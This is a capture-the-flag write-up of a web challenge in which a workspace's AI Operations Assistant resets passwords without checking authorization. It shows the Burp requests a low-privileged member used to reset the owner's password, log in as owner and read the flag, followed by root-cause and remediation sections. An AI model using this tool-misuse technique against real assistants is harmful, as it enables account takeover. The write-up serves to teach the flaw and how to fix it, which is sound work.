# Granted - CTF Write-up

![challenge](images/challenge.png)

## Challenge Summary

Granted is a workspace dashboard with an Operations Assistant built into the UI.

The assistant can look up workspace accounts and reset passwords. The challenge description hinted that the feature was useful for support, but nobody had checked whose accounts a normal member was allowed to ask it to modify.

That made the goal pretty clear: test whether a low-privileged member could use the assistant to touch a more privileged account.

## Initial Recon

After opening the challenge, I landed on a Granted dashboard for a normal workspace member.

![homepage](images/homepage.png)

The sidebar showed the current user as a `Member`, and the top bar had an `Ask Assistant` button.

The assistant introduced itself with:

```text
Hi <member-name>, I can help with your workspace accounts.
I can look up an account or reset a password. What do you need?
```

![assistant intro](images/assistant_intro.png)

Since the assistant explicitly mentioned account lookup and password reset, I started by mapping the visible accounts in the workspace.

## Finding the Target Account

The `Team` page listed the current user and a few other workspace members.

![team page](images/team_page.png)

The important detail was that one account had the `Owner` role. I treated that as the high-value target because the `Developers` page also had an owner-only section.

As a normal member, the owner-only section was locked:

![locked developer page](images/developers_locked.png)

The page said the settlement signing key was visible to workspace owners only. That looked like the most likely place for the flag.

## Frontend Analysis

The assistant JavaScript showed that chat messages are sent to a single backend endpoint:

```http
POST /api/assistant/chat
Host: <challenge-host>
Content-Type: application/json
```

With a JSON body like:

```json
{
  "messages": [
    {
      "role": "user",
      "content": "look up my account"
    }
  ]
}
```

The frontend also had special handling for password reset results. If the response contained a `temporary_password` value, the UI rendered a password reset card.

That meant successful exploitation would probably come back directly in the API response.

## Working in Burp

I kept Burp open while using the site so I could watch exactly what the assistant was doing.

After sending a normal lookup from the browser, the important request showed up in Burp HTTP history.

The request was a JSON POST to the assistant endpoint:

```http
POST /api/assistant/chat HTTP/2
Host: <challenge-host>
Content-Type: application/json

{
  "messages": [
    {
      "role": "user",
      "content": "look up <member-email>"
    }
  ]
}
```

The response returned normal account details for the current member, so I knew this was the right request to test.

I sent this request to Burp Repeater and kept the headers, cookies, and endpoint the same. The only thing I changed was the `content` value inside the JSON body.

First, I replaced the member email with the owner email:

```http
POST /api/assistant/chat HTTP/2
Host: <challenge-host>
Content-Type: application/json

{
  "messages": [
    {
      "role": "user",
      "content": "look up <owner-email>"
    }
  ]
}
```

Burp showed that the server returned `200 OK` with the owner account details.

This was the first real authorization issue: a normal member could ask the assistant about an owner account.

## Resetting the Owner Password

After confirming lookup was not scoped correctly, I used the same Repeater tab to try the more dangerous action: password reset.

Again, I did not need to change the endpoint or cookies. I only changed the message text:

```http
POST /api/assistant/chat HTTP/2
Host: <challenge-host>
Content-Type: application/json

{
  "messages": [
    {
      "role": "user",
      "content": "reset the password for <owner-email>"
    }
  ]
}
```

![owner reset](images/owner_reset.png)

Burp showed another `200 OK` response. This time, the assistant accepted the request and returned a temporary password for the owner account.

I am intentionally not including the temporary password here, but the response had this structure:

```json
{
  "reply": "The password for <owner-email> has been reset to <temporary-password>...",
  "results": [
    {
      "email": "<owner-email>",
      "ok": true,
      "role": "owner",
      "temporary_password": "<temporary-password>"
    }
  ]
}
```

At this point, the bug was confirmed in Burp. A low-privileged member session could reset an owner password through the assistant API.

## Logging in as the Owner

Next, I used Burp to check the login flow. The browser submitted the login form to:

```http
POST /api/login
Host: <challenge-host>
Content-Type: application/x-www-form-urlencoded
```

I sent the login request with the owner email and the temporary password returned by the assistant.

```http
POST /api/login HTTP/2
Host: <challenge-host>
Content-Type: application/x-www-form-urlencoded

email=<owner-email>&password=<temporary-password>
```

The response set a new session cookie and redirected to the Developers page.

The sidebar now showed the owner account instead of the original member account.

## Reading the Owner-Only Secret

With the owner session active, I opened the Developers page again.

The previously locked settlement signing key was now visible.

![settlement key](images/settlement_key.png)

The owner-only key contained the flag:

```text
WEBVERSE{f797e14db02b540e5c7cf5d6aaee6b4c}
```

## Flag

```text
WEBVERSE{f797e14db02b540e5c7cf5d6aaee6b4c}
```

## Root Cause

The Operations Assistant exposed privileged account actions without enforcing proper authorization.

The normal application UI recognized the difference between members and owners. For example, the settlement signing key was hidden from members and only shown to owners.

But the assistant's backend tools did not apply the same access control. A member could ask the assistant to:

* look up the owner account
* reset the owner account password
* receive the owner's temporary password

The vulnerable behavior was effectively:

```text
member -> assistant -> reset password for owner -> temporary owner password returned
```

Because the temporary password was returned directly in the assistant response, exploitation did not require guessing, brute force, or any out-of-band step.

## Impact

The vulnerability allowed privilege escalation from a workspace member to a workspace owner.

In this challenge, that gave access to the owner-only settlement signing key and the flag.

In a real application, this kind of bug could allow an attacker to:

* take over privileged workspace accounts
* access owner-only secrets
* change workspace settings
* rotate or steal API keys
* approve payments or payouts
* invite persistence accounts
* lock legitimate owners out of the workspace

The key issue is not only that the assistant could reset passwords. It is that it made the reset decision without checking whether the requester was allowed to reset that specific account.

## Remediation

Assistant tools need the same authorization model as the rest of the application.

Recommended fixes:

* Enforce server-side authorization on every assistant tool
* Check the requester role before account lookup or password reset
* Prevent members from resetting owner or peer accounts
* Require stronger verification for privileged account resets
* Do not return temporary passwords directly in chat responses
* Log and alert on privileged account reset attempts
* Keep assistant tool permissions scoped to the current user
* Add regression tests for member-to-owner access attempts
* Treat LLM or assistant output as untrusted workflow input

A safer design would allow a member to reset only their own password:

```text
reset my password -> allowed
reset owner password -> denied
```

The assistant should never become a bypass around the application's normal role checks.

## Conclusion

Granted had a normal-looking workspace assistant that could look up accounts and reset passwords.

The main application UI hid owner-only secrets from normal members, but the assistant backend did not enforce the same boundary. By asking the assistant to reset the owner account password, I received a temporary owner password, signed in as the owner, and opened the Developers page.

The owner-only settlement signing key contained the flag:

```text
WEBVERSE{f797e14db02b540e5c7cf5d6aaee6b4c}
```
